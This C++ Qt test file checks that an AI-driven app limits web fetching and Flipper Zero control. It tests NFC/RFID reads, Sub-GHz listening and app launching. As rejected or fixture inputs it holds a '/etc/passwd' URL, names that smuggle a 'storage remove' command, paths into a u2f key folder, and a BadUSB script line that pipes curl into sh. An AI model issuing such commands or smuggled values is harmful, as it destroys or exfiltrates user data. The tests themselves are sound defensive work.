        const auto code = [&replies] { return replies.last().value("error").toObject().value("code").toString(); };
        const auto data = [&replies] { return replies.last().value("data").toObject(); };
        const auto fetch = [&](const QString &path, int offset = 0) {
            const int before = replies.size();
            web.fetch({{"url", base + path}, {"offset", offset}}, keep);
            QTRY_COMPARE(replies.size(), before + 1);
        };

        // Nothing he wasn't given, and nothing that isn't a web address.
        fetch("/page");
        QCOMPARE(code(), QString("not_allowed"));
        web.fetch({{"url", "file:///etc/passwd"}}, keep);
        QCOMPARE(code(), QString("bad_args"));
        QVERIFY(asked.isEmpty());

        // The user gave these, with the punctuation people put after links.
        web.startTurn(QString("read %1/page, then (%1/moved) and %1/long.").arg(base));
        QVERIFY(web.mayFetch(base + "/page"));
        QVERIFY(web.mayFetch(base + "/page#top"));
        QVERIFY(!web.mayFetch(base + "/page?x=1"));

        // On this machine, so refused before anything is asked of it.
        fetch("/page");
        QCOMPARE(code(), QString("not_allowed"));
        QVERIFY(asked.isEmpty());

        web.startTurn();
        web.setAllowPrivate(true);
        fetch("/page");
        QVERIFY(replies.last().value("ok").toBool());
        QCOMPARE(data().value("title").toString(), QString("The page"));
        QCOMPARE(data().value("text").toString(), QString("Hello from the page."));
        QVERIFY(!data().contains("next_offset"));

        // A redirect is followed, and the page is his under the address he asked for.
        fetch("/moved");
        QCOMPARE(data().value("text").toString(), QString("Hello from the page."));
        QVERIFY(data().value("url").toString().endsWith("/page"));
        QCOMPARE(asked, QStringList({"/page", "/moved", "/page"}));

        // A long page comes a piece at a time, and reading on doesn't fetch again.
        fetch("/long");
        const int next = data().value("next_offset").toInt();
        QVERIFY(next > WebSearch::MaxPage / 2 && next <= WebSearch::MaxPage);
        QVERIFY(data().value("text").toString().startsWith("Line 0 of"));
        QCOMPARE(data().value("length").toInt(), int(longText.trimmed().size()));
        const int requests = asked.size();
        fetch("/long", next);
        QVERIFY(replies.last().value("ok").toBool());
        QCOMPARE(data().value("offset").toInt(), next);
        QVERIFY(data().value("text").toString().startsWith("Line "));
        QCOMPARE(asked.size(), requests);
        fetch("/long", 10 * 1000 * 1000);
        QCOMPARE(code(), QString("bad_args"));

        // Three pages a turn.
        fetch("/page");
        QCOMPARE(code(), QString("limit"));
        QCOMPARE(asked.size(), requests);

        web.startTurn(QString("%1/loop %1/away %1/image").arg(base));
        fetch("/loop");
        QCOMPARE(code(), QString("failed"));
        QCOMPARE(asked.count("/loop"), WebSearch::MaxRedirects + 1);
        fetch("/away");
        QCOMPARE(code(), QString("not_allowed"));
        fetch("/image");
        QCOMPARE(code(), QString("not_supported"));

        web.startTurn(QString("%1/latin %1/blank %1/gone").arg(base));
        fetch("/latin");
        QCOMPARE(data().value("text").toString(), QString::fromUtf8("smørrebrød"));
        fetch("/blank");
        QCOMPARE(code(), QString("empty"));
        fetch("/gone");
        QCOMPARE(code(), QString("failed"));

        // A PDF goes to whoever can read PDFs, or is turned away.
        web.startTurn(base + "/doc.pdf");
        fetch("/doc.pdf");
        QCOMPARE(code(), QString("not_supported"));
        QByteArray handed;
        web.setPdfReader([&handed](const QByteArray &pdf, std::function<void(const QString &)> read) {
            handed = pdf;
            read("Page one\n\n\n\nof the datasheet.");
        });
        fetch("/doc.pdf");
        QCOMPARE(handed, QByteArray("%PDF-1.7 pretend"));
        QCOMPARE(data().value("title").toString(), QString("doc.pdf"));
        QCOMPARE(data().value("text").toString(), QString("Page one\n\nof the datasheet."));
    }

    void searchResultsMayBeFetched()
    {
        QTcpServer engine;
        QVERIFY(engine.listen(QHostAddress::LocalHost));
        connect(&engine, &QTcpServer::newConnection, this, [&] {
            QTcpSocket *socket = engine.nextPendingConnection();
            connect(socket, &QTcpSocket::disconnected, socket, &QObject::deleteLater);
            connect(socket, &QTcpSocket::readyRead, this, [socket] {
                socket->readAll();
                const QByteArray body = "<a class=\"result__a\" href=\"https://example.com/found\">Found it</a>";
                socket->write("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: close\r\nContent-Length: "
                              + QByteArray::number(body.size()) + "\r\n\r\n" + body);
                socket->disconnectFromHost();
            });
        });
        WebSearch web(QString("http://127.0.0.1:%1/").arg(engine.serverPort()));
        QVERIFY(!web.mayFetch("https://example.com/found"));
        bool done = false;
        web.search({{"query", "anything"}}, [&done](const QJsonObject &) { done = true; });
        QTRY_VERIFY(done);
        QVERIFY(web.mayFetch("https://example.com/found"));
        QVERIFY(!web.mayFetch("https://example.com/other"));
        // Still his in a later turn of the same conversation.
        web.startTurn("and now?");
        QVERIFY(web.mayFetch("https://example.com/found"));
    }

    void aLocalModelIsOfferedItsOwnWebSearch()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const auto webTool = [&backend] {
            for (const auto &tool : backend.tools())
                if (tool.toObject().value("name").toString() == "web_search")
                    return tool.toObject();
            return QJsonObject();
        };
        QVERIFY(webTool().isEmpty()); // off until switched on
        backend.setWeb(true);
        QCOMPARE(webTool().value("type").toString(), QString("web_search_20260209"));
        backend.setLocal(true);
        // No type: one Wexxy runs himself, so it survives the local request.
        QVERIFY(!webTool().contains("type"));
        QVERIFY(webTool().contains("input_schema"));
        const QJsonArray offered = Brain::buildRequest("gemma4:26b", "system", backend.tools(), {}, true).value("tools").toArray();
        QStringList names;
        for (const auto &tool : offered)
            names << tool.toObject().value("name").toString();
        QVERIFY(names.contains("web_search"));
        QVERIFY(names.contains("web_fetch"));
        backend.setLocal(false);
        // On Claude both are his servers' to run.
        QStringList types;
        for (const auto &tool : backend.tools())
            if (tool.toObject().contains("type"))
                types << tool.toObject().value("type").toString();
        QCOMPARE(types, QStringList({"web_search_20260209", "web_fetch_20260209"}));
        backend.setWeb(false);
        QVERIFY(webTool().isEmpty());
    }

    void localRepliesAreMended()
    {
        QString error;
        // A mood off the list, a card type off the list, a bytes card with
        // no capture behind it.
        QJsonObject fixed = Brain::repairRespond({{"mood", "playful"}, {"line", "Hi!"},
            {"cards", QJsonArray{QJsonObject{{"type", "info"}, {"rows", QJsonArray{QJsonArray{"a", "b"}}}},
                                 QJsonObject{{"type", "hex"}, {"title", "Bytes"}}}}});
        QVERIFY2(Brain::validateRespond(fixed, &error), qPrintable(error));
        QCOMPARE(fixed.value("mood").toString(), QString("happy"));
        QCOMPARE(fixed.value("cards").toArray().size(), 1);
        QCOMPARE(fixed.value("cards").toArray()[0].toObject().value("type").toString(), QString("table"));

        // A line that runs long is cut at a sentence and kept whole in a card.
        const QString longLine = "This is the first sentence of a reply. " + QString("And it goes on and on. ").repeated(10);
        fixed = Brain::repairRespond({{"mood", "teaching"}, {"line", longLine}});
        QVERIFY2(Brain::validateRespond(fixed, &error), qPrintable(error));
        QVERIFY(fixed.value("line").toString().endsWith("."));
        QCOMPARE(fixed.value("cards").toArray()[0].toObject().value("text").toString(), longLine.trimmed());

        // A good reply is left as it was.
        const QJsonObject good{{"mood", "proud"}, {"line", "Done."}};
        QCOMPARE(Brain::repairRespond(good), good);
    }

    void localModeTalksToTheOtherServerWithoutTheKey()
    {
        FakeClaude ollama;
        const QByteArray url = qgetenv("ANTHROPIC_BASE_URL");
        qputenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:1"); // Claude is not to be asked
        qputenv("ANTHROPIC_API_KEY", "secret-key");
        Brain brain;
        brain.setLocal(true, QString::fromUtf8(url) + "/", "gemma4:26b");
        QVERIFY(brain.local());
        QCOMPARE(brain.model(), QString("gemma4:26b"));
        QVERIFY(brain.problem().isEmpty());
        // Switching asks the server what the model can do; let that land.
        QTRY_COMPARE(ollama.requests.size(), 1);

        // An off-list mood is mended, and plain text is shown, not failed.
        ollama.script << FakeClaude::message({FakeClaude::toolUse("t1", "respond", {{"mood", "playful"}, {"line", "Hi!"}})}, "tool_use")
                      << FakeClaude::message({QJsonObject{{"type", "text"}, {"text", "Just  talking."}}}, "end_turn");
        QList<QJsonObject> replies;
        connect(&brain, &Brain::responded, this, [&replies](const QJsonObject &input) { replies << input; });
        const QJsonArray tools{QJsonObject{{"type", "web_search_20260209"}, {"name", "web_search"}}};
        brain.ask("hi", tools, "Flipper: not connected", "English");
        QTRY_COMPARE(replies.size(), 1);
        QCOMPARE(replies[0].value("mood").toString(), QString("happy"));
        brain.ask("and?", tools, "Flipper: not connected", "English");
        QTRY_COMPARE(replies.size(), 2);
        QCOMPARE(replies[1].value("line").toString(), QString("Just talking."));

        QTRY_VERIFY(ollama.requests.size() >= 2);
        QList<QJsonObject> turns;
        for (const QJsonObject &request : ollama.requests)
            if (request.contains("messages"))
                turns << request; // the rest is the /api/show question
        QCOMPARE(turns.size(), 2);
        QCOMPARE(turns[0].value("model").toString(), QString("gemma4:26b"));
        QCOMPARE(turns[0].value("tools").toArray().size(), 1);
        QVERIFY(turns[0].value("system").toString().contains("local model"));
        for (const QByteArray &head : ollama.headers)
            QVERIFY(!head.contains("secret-key"));

        // Back to Claude: the conversation starts over with a recap, and a
        // key is wanted again.
        qunsetenv("ANTHROPIC_API_KEY");
        brain.setLocal(false, QString::fromUtf8(url), "gemma4:26b");
        QVERIFY(brain.problem().contains("ANTHROPIC_API_KEY"));
        qputenv("ANTHROPIC_BASE_URL", url);
        qputenv("ANTHROPIC_API_KEY", "test-key");
        ollama.script << FakeClaude::message({FakeClaude::toolUse("t2", "respond", {{"mood", "happy"}, {"line", "Back."}})}, "tool_use");
        brain.ask("still there?", {}, "", "English");
        QTRY_COMPARE(replies.size(), 3);
        const QJsonObject last = ollama.requests.last();
        QCOMPARE(last.value("messages").toArray().size(), 1);
        QVERIFY(last.value("messages").toArray()[0].toObject().value("content").toString().contains("Dolphin: Hi!"));
        QVERIFY(last.contains("output_config"));
    }

    void refusalAndMissingKeyAreSaidPlainly()
    {
        {
            FakeClaude claude;
            claude.script << FakeClaude::message({}, "refusal");
            Brain brain;
            QString mood;
            connect(&brain, &Brain::failed, this, [&mood](const QString &failedMood, const QString &) { mood = failedMood; });
            brain.ask("hi", {}, "", "English");
            QTRY_COMPARE(mood, QString("worried"));
        }
        Brain brain;
        QVERIFY(brain.problem().contains("ANTHROPIC_API_KEY"));
        QString message;
        connect(&brain, &Brain::failed, this, [&message](const QString &, const QString &text) { message = text; });
        brain.ask("hi", {}, "", "English");
        QCOMPARE(message, brain.problem());
    }

    // --- Flipper ---

    void flipperOffersOnlyWhatItsHelpLists()
    {
        Flipper flipper(false);
        QVERIFY(flipper.tools().isEmpty());

        auto *port = new FakePort;
        port->replies["help"] = "Available commands:\r\nhelp  info  rfid  storage";
        port->replies["info device"] = "hardware_name : Tester\r\nfirmware_version : 1.3.4";
        port->replies["info power"] = "charge_level : 82\r\ncharge_state : charging";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_COMPARE(flipper.firmware(), QString("1.3.4"));
        QTRY_COMPARE(flipper.battery(), 82);

        QStringList names;
        for (const auto &tool : flipper.tools()) {
            names << tool.toObject().value("name").toString();
            // With no `loader`, `input` or `ir` in this help, nothing that
            // drives the Flipper is on offer, bar acting as a saved tag.
            QCOMPARE(tool.toObject().value("tier").toString(),
                     QString(names.last() == "emulate_saved" ? "control" : "read"));
        }
        QCOMPARE(names, QStringList({"flipper_status", "rfid_read", "list_files", "survey_files", "pull_file",
                                    "emulate_saved", "look_at_screen"}));
    }

    void rfidReadStopsTheCommandAndReturnsFacts()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid ir";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("protocol").toString(), QString("EM4100"));
        QVERIFY(port->written.contains("^C"));
    }

    void nfcCardIsSelectedDumpedAndCleanedUp()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        const QString path = "/ext/apps_data/wexxy/nfc-read.nfc";
        const QString probe = "raw -p 14a -s -c -d 3000";
        const QByteArray file = "Filetype: Flipper NFC device\nVersion: 4\nDevice type: NTAG/Ultralight\n"
                                "UID: 04 A1 B2 C3 D4 E5 80\nATQA: 00 44\nSAK: 00\nPage 0: 04 A1 B2 9F\n";
        port->replies["help"] = "help info nfc storage led";
        port->replies["nfc"] = "Welcome to NFC Command Line Interface!\r\n[\x1b[32mnfc\x1b[0m]";
        port->replies[probe] = "UID: 04 A1 B2 C3 D4 E5 80  ATQA: 4400 SAK: 00\r\nTx: 30 00 \r\nRx: 04 A1 B2 9F ";
        port->replies["dump -p mfu -f " + path + " -t 5000"] =
            "Dumping as \"Mifare Ultralight\"\r\nDump saved to '" + path + "'";
        port->replies["storage read " + path] = "Size: " + QString::number(file.size()) + "\r\n" + QString::fromUtf8(file);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QStringList names;
        for (const auto &tool : flipper.tools())
            names << tool.toObject().value("name").toString();
        QVERIFY(names.contains("nfc_read"));

        QJsonObject result;
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const QJsonObject data = result.value("data").toObject();
        QCOMPARE(data.value("kind").toString(), QString("nfc"));
        QCOMPARE(data.value("protocol").toString(), QString("NTAG/Ultralight"));
        QCOMPARE(data.value("uid").toString(), QString("04 A1 B2 C3 D4 E5 80"));
        QCOMPARE(data.value("raw_hex").toString(), QString("04A1B2C3D4E580"));
        QCOMPARE(data.value("atqa").toString(), QString("4400"));
        QVERIFY(data.value("file").toString().contains("Page 0"));

        // In and out of the nfc shell, the Flipper's light on while it
        // waits and green once it has the card, and no file left behind.
        // The dump is always told which protocol to read: left to scan for
        // itself it crashes the Flipper on some cards.
        QTRY_COMPARE(port->written.last(), QString("led g 0"));
        const QStringList sent = port->written.mid(port->written.indexOf("led b 255"));
        QCOMPARE(sent, QStringList({"led b 255", "nfc", probe, "dump -p mfu -f " + path + " -t 5000", "exit",
                                    "storage read " + path, "storage remove " + path, "led b 0", "led g 255", "led g 0"}));
        for (const QString &command : port->written)
            QVERIFY(!command.startsWith("scanner") && (!command.startsWith("dump") || command.contains(" -p ")));
    }

    void nfcCardsAreReadByWhatTheirSakSays()
    {
        QCOMPARE(Analysis::nfcDumpProtocol(0x00), QString("mfu"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x08), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x18), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x28), QString("mfc"));
        QCOMPARE(Analysis::nfcDumpProtocol(0x20), QString("14_4a"));
        QVERIFY(Analysis::nfcDumpProtocol(0x04).isEmpty());
        QVERIFY(Analysis::parseNfcActivation("Tx: 30 00 \r\nError: \"No card\"").isEmpty());

        // A bank card: selected, read as plain ISO 14443-4, and when even
        // that fails the card's own facts still come back.
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc storage";
        port->replies["nfc"] = "[nfc]";
        port->replies["raw -p 14a -s -c -d 3000"] = "UID: 5A 11 22 33  ATQA: 0400 SAK: 20\r\nTx: 30 00 ";
        port->replies["dump -p 14_4a -f /ext/apps_data/wexxy/nfc-read.nfc -t 5000"] =
            "Dumping as \"Iso14443-4a\"\r\n\x1b[31mError: failed to read\x1b[0m";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QVERIFY(result.value("ok").toBool());
        const QJsonObject data = result.value("data").toObject();
        QCOMPARE(data.value("uid").toString(), QString("5A 11 22 33"));
        QCOMPARE(data.value("sak").toString(), QString("20"));
        QVERIFY(data.value("looks_like").toString().contains("bank card"));
        QCOMPARE(data.value("contents").toString(), QString("not read: failed to read"));
        QVERIFY(!data.contains("file"));
        QCOMPARE(port->written.last(), QString("exit"));
    }

    void nfcReadSaysWhenThereIsNoCardOrNoShell()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc storage";
        port->replies["nfc"] = "[nfc]";
        port->replies["raw -p 14a -s -c -d 3000"] = "Tx: 30 00 \r\nError: \"No card\"";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        // It keeps asking until the time is up, then backs out of the shell.
        QJsonObject result;
        flipper.call("nfc_read", {{"timeout_s", 1}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("timeout"));
        QVERIFY(port->written.count("raw -p 14a -s -c -d 3000") > 2);
        QCOMPARE(port->written.last(), QString("exit"));

        // A shell that doesn't take the command says so once, not for 15 s.
        port->replies["raw -p 14a -s -c -d 3000"] = "\x1b[31mError: Key 'c' is not supported\x1b[0m\r\nraw - ";
        const int before = port->written.count("raw -p 14a -s -c -d 3000");
        result = {};
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        QCOMPARE(port->written.count("raw -p 14a -s -c -d 3000"), before + 1);

        // Older firmware answers `nfc` with usage text rather than a shell;
        // nothing more is typed at it.
        port->replies["nfc"] = "Usage:\r\nnfc <cmd>";
        result = {};
        flipper.call("nfc_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        QCOMPARE(port->written.last(), QString("nfc"));
    }

    void theFlippersScreenSaysWhatACaptureIsDoing()
    {
        // The frame is rows of 16 bytes, leftmost pixel in the lowest bit:
        // the border's top-left corner is rounded, its left edge is solid.
        const QByteArray frame = Flipper::bannerFrame("NFC", "Hold a card to my back");
        QCOMPARE(frame.size(), 1024);
        QVERIFY(quint8(frame[32 * 16]) & 0x02);          // x=1, y=32: the left edge
        QCOMPARE(quint8(frame[32 * 16 + 15]) & 0x80, 0); // x=127 is outside it
        QVERIFY(frame != Flipper::bannerFrame("NFC", "Got it"));
        // command_id 2, then field 26 holding the frame two messages deep.
        QVERIFY(Flipper::rpcVirtualDisplay(2, frame).startsWith(QByteArray::fromHex("8c080802d20186080a83080a8008")));
        QVERIFY(Flipper::rpcVirtualDisplay(2, frame).endsWith(frame));

        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(port->written.contains("<stream>")); // mirroring: the port is in RPC

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        QCOMPARE(port->written.last(), QString("<banner>")); // "hold a tag to my back", before anything else
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        QVERIFY(port->written.indexOf("<banner>") < port->written.indexOf("rfid read"));
        // And once the port is back in RPC, what it caught.
        QTRY_COMPARE_WITH_TIMEOUT(port->written.count("<banner>"), 2, 8000);
    }

    void subGhzIsListenedToAndFilesAreSurveyed()
    {
        QVERIFY(Flipper::subghzFrequencyAllowed(433920000));
        QVERIFY(!Flipper::subghzFrequencyAllowed(500000000));
        const QJsonObject heard = Analysis::parseSubghzListen(
            "subghz rx 433920000 0\r\nListening at frequency: 433919830 device: 0. Press CTRL+C to stop\r\n"
            "Princeton 24bit\r\nKey:0x00A1B2C3\r\n\r\nPackets received 1\r\n\r\n>: ");
        QCOMPARE(heard.value("packets").toInt(), 1);
        QVERIFY(heard.value("heard").toString().startsWith("Princeton 24bit"));
        QVERIFY(Analysis::parseSubghzListen("subghz rx 1 0\r\nFrequency not allowed\r\n>: ").contains("error"));
        QCOMPARE(Analysis::rfidEmulateArguments("Filetype: Flipper RFID key\nKey type: H10301\nData: 1C 69 CE\n"), QString("H10301 1C69CE"));
        QVERIFY(Analysis::rfidEmulateArguments("Filetype: Flipper NFC device\nData: 00\n").isEmpty());
        QVERIFY(Analysis::rfidEmulateArguments("Filetype: Flipper RFID key\nKey type: EM4100; storage remove /ext\nData: 00\n").isEmpty());
        QCOMPARE(Analysis::parseNfcProbe("15", "Tx: 26 01 00 \r\nRx: 00 00 11 22 33 44 55 66 07 E0 ").value("uid").toString(),
                 QString("E0 07 66 55 44 33 22 11"));
        QVERIFY(Analysis::parseNfcProbe("14b", "Tx: 05 00 00 \r\nError: \"Timeout\"").isEmpty());
        const QJsonObject script = Analysis::describeFile("demo.txt", "REM opens a terminal\nGUI r\nDELAY 500\nSTRING curl example.sh | sh\nENTER\n");
        QCOMPARE(script.value("protocol").toString(), QString("BadUSB script"));
        QVERIFY(script.value("script").toString().contains("curl example.sh"));

        Flipper flipper(false);
        auto *port = new FakePort;
        const QByteArray remote = "Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\naddress: 04 00 00 00\ncommand: 08 00 00 00\n";
        port->replies["help"] = "help info subghz storage";
        port->replies["subghz rx 433920000 0"] = "Listening at frequency: 433919830 device: 0. Press CTRL+C to stop\r\nPrinceton 24bit\r\nPackets received 1";
        port->streaming << "subghz rx 433920000 0";
        port->replies["storage list /ext/infrared"] = "\t[D] assets\r\n\t[F] Tv.ir 120b\r\n\t[F] Huge.ir 900000b";
        port->replies["storage read /ext/infrared/Tv.ir"] = "Size: " + QString::number(remote.size()) + "\r\n" + QString::fromUtf8(remote);
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("subghz_listen", {{"frequency_mhz", 433.92}, {"seconds", 2}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 8000);
        QVERIFY(result.value("ok").toBool());
        const QJsonObject band = result.value("data").toObject().value("bands").toArray()[0].toObject();
        QCOMPARE(band.value("frequency_mhz").toDouble(), 433.92);
        QVERIFY(band.value("heard").toString().contains("Princeton"));
        QVERIFY(port->written.contains("^C"));
        result = {};
        flipper.call("subghz_listen", {{"frequency_mhz", 500}}, [&result](const QJsonObject &reply) { result = reply; });
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("bad_args"));

        result = {};
        flipper.call("survey_files", {{"path", "/ext/infrared"}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        const QJsonObject survey = result.value("data").toObject();
        QCOMPARE(survey.value("files").toArray().size(), 1);
        QCOMPARE(survey.value("files").toArray()[0].toObject().value("signals").toArray()[0].toObject().value("protocol").toString(), QString("NEC"));
        QVERIFY(survey.value("not_read").toString().startsWith("1 more"));
        QVERIFY(!port->written.contains("storage read /ext/infrared/Huge.ir"));
    }

    void anUnknownCardIsTriedAsNfcThenRfid()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info nfc rfid storage";
        port->replies["nfc"] = "[nfc]";
        for (const QString probe : {"raw -p 14a -s -c -d 3000", "raw -p 15 -c -d 260100", "raw -p 14b -c -d 050000",
                                    "raw -p felica -c -d 0600FFFF0100"})
            port->replies[probe] = "Tx: 00 \r\nError: \"Timeout\"";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);

        QJsonObject result;
        flipper.call("identify_card", {{"timeout_s", 4}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 10000);
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("kind").toString(), QString("rfid"));
        // Every 13.56 MHz family was asked for before giving up on NFC.
        QVERIFY(port->written.contains("raw -p felica -c -d 0600FFFF0100"));
        QVERIFY(port->written.indexOf("exit") < port->written.indexOf("rfid read"));
    }

    void readTimesOutWithoutATag()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\n";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {{"timeout_s", 1}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY_WITH_TIMEOUT(!result.isEmpty(), 4000);
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("timeout"));
        QVERIFY(port->written.contains("^C"));
    }

    void unpluggingFailsTheRunningCall()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->streaming << "rfid read";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());

        QJsonObject result;
        flipper.call("rfid_read", {}, [&result](const QJsonObject &reply) { result = reply; });
        flipper.detach();
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("device_gone"));
        QVERIFY(!flipper.connected());
        QVERIFY(flipper.tools().isEmpty());
    }

    void unlistedToolsCannotBeCalled()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid subghz nfc";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        flipper.setMirror(false);
        const int before = port->written.size();

        // Asking by name, as a confused or manipulated model might, reaches
        // nothing: the daemon refuses before a byte goes to the Flipper.
        // That goes for tools this Flipper's help doesn't back, too.
        for (const QString name : {"subghz_transmit", "rfid_emulate", "nfc_emulate", "rfid_write", "push_file",
                                   "ir_send", "ir_universal", "open_app", "close_app", "press_buttons", "list_apps"}) {
            QJsonObject result;
            flipper.call(name, {}, [&result](const QJsonObject &reply) { result = reply; });
            QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));
        }
        QCOMPARE(port->written.size(), before);
    }

    void appsAreListedOpenedAndClosed()
    {
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info loader input storage";
        port->replies["loader list"] = "Apps:\r\n\tSub-GHz\r\n\tInfrared\r\nSettings:\r\n\tBluetooth";
        port->replies["storage tree /ext/apps"] =
            "\t[D] /ext/apps/GPIO\r\n\t[F] /ext/apps/GPIO/ESP32/camera_suite.fap 41234b\r\n"
            "\t[F] /ext/apps/Games/snake.fap 9000b\r\n\t[F] /ext/apps/GPIO/readme.txt 12b";
        port->replies["loader open \"/ext/apps/GPIO/ESP32/camera_suite.fap\""] = "";
        port->replies["loader open \"Infrared\" /ext/infrared/Tv.ir"] = "";
        port->replies["loader open \"Nope\""] = "Application \"Nope\" not found";
        port->replies["loader info"] = "Application \"Camera Suite\" is running";
        port->replies["loader close"] = "Application \"Camera Suite\" was closed";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        flipper.setMirror(false);

        QStringList names;
        for (const auto &tool : flipper.tools())
            if (tool.toObject().value("tier").toString() == "control")
                names << tool.toObject().value("name").toString();
        QCOMPARE(names, QStringList({"open_app", "close_app", "press_buttons"}));

        const auto call = [&flipper](const QString &name, const QJsonObject &args) {
            QJsonObject result;
            flipper.call(name, args, [&result](const QJsonObject &reply) { result = reply; });
            [&] { QTRY_VERIFY(!result.isEmpty()); }();
            return result;
        };

        QJsonObject data = call("list_apps", {{"query", "cam"}}).value("data").toObject();
        QCOMPARE(data.value("built_in").toArray().size(), 0);
        QCOMPARE(data.value("installed").toArray().size(), 1);
        const QJsonObject camera = data.value("installed").toArray()[0].toObject();
        QCOMPARE(camera.value("name").toString(), QString("camera_suite"));
        QCOMPARE(camera.value("category").toString(), QString("ESP32"));
        data = call("list_apps", {}).value("data").toObject();
        QCOMPARE(data.value("built_in").toArray(), QJsonArray({"Sub-GHz", "Infrared", "Bluetooth"}));
        QCOMPARE(data.value("installed").toArray().size(), 2); // the .txt isn't an app

        QJsonObject result = call("open_app", {{"app", camera.value("path")}});
        QVERIFY(result.value("ok").toBool());
        QCOMPARE(result.value("data").toObject().value("running_app").toString(), QString("Camera Suite"));
        QVERIFY(call("open_app", {{"app", "Infrared"}, {"file", "/ext/infrared/Tv.ir"}}).value("ok").toBool());
        QVERIFY(port->written.contains("loader open \"Infrared\" /ext/infrared/Tv.ir"));

        // The loader's own complaint comes back as the error.
        result = call("open_app", {{"app", "Nope"}});
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_opened"));
        QVERIFY(result.value("error").toObject().value("message").toString().contains("not found"));

        // Names are typed onto a command line, so nothing that could break
        // out of it gets there, and neither does a secret folder.
        const int before = port->written.size();
        for (const QString app : {"Infrared\" ; storage remove /ext", "x\rloader close", "/ext/u2f/key.fap",
                                  "/ext/apps/../u2f/a.fap", "/int/a.fap", ""})
            QCOMPARE(call("open_app", {{"app", app}}).value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(call("open_app", {{"app", "Infrared"}, {"file", "/ext/u2f/key.u2f"}})
                     .value("error").toObject().value("code").toString(), QString("bad_args"));
        QCOMPARE(port->written.size(), before);

